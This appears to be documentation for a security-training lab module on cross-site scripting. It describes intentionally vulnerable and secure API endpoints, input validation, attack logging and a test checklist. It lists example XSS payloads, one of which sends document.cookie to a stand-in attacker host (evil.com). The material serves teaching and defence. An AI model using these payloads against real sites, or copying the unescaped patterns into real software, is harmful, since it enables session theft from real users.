# Module 03: Cross-Site Scripting (XSS)

## Scope

Module 3 covers stored and reflected XSS patterns and secure handling with validation and output encoding.

## Backend File

- `backend/routes/modules/xss.js`

## Frontend File

- `frontend/src/pages/modules/XSSLab.jsx`

## API Endpoints

- `POST /api/xss/comment/vulnerable`
- `POST /api/xss/comment/secure`
- `GET /api/xss/comments`
- `GET /api/xss/reflected/vulnerable`
- `GET /api/xss/reflected/secure`
- `GET /api/xss/csp-headers`

## Data Layer

- Route-local `Comment` mongoose model:
  - `author`
  - `content`
  - `contentSafe`
  - `isXSS`
  - metadata fields

## Vulnerable Path Details

- `comment/vulnerable` stores raw content.
- `reflected/vulnerable` returns HTML and injects user query directly into template output.

## Secure Path Details

- Input checks with Joi (`comment/secure`).
- XSS pattern detector blocks suspicious payloads.
- Manual HTML encoding for output-safe rendering.
- Optional CSP demonstration endpoint.

## Attack Logging

- XSS attempts logged as `xss_injection` in `AttackLog`.
- Log payloads include request data and context.

## Frontend Behavior

`XSSLab.jsx` provides:

- Payload buttons for common XSS vectors
- Submit vulnerable vs secure comment actions
- Comment feed refresh and render
- Result boxes showing blocked/unblocked outcomes

## Example Payloads Used In UI

- `<script>alert('XSS pwned!')</script>`
- `<img src=x onerror="alert(document.cookie)">`
- `<svg onload=alert(1)>`
- `<script>fetch('http://evil.com?c='+document.cookie)</script>`
- `<iframe src='http://evil.com'></iframe>`

## Test Checklist

- Confirm vulnerable comment endpoint stores payloads without blocking.
- Confirm secure comment endpoint rejects suspicious patterns.
- Confirm reflected vulnerable route can echo payload in HTML response.
- Confirm reflected secure route blocks suspicious input.

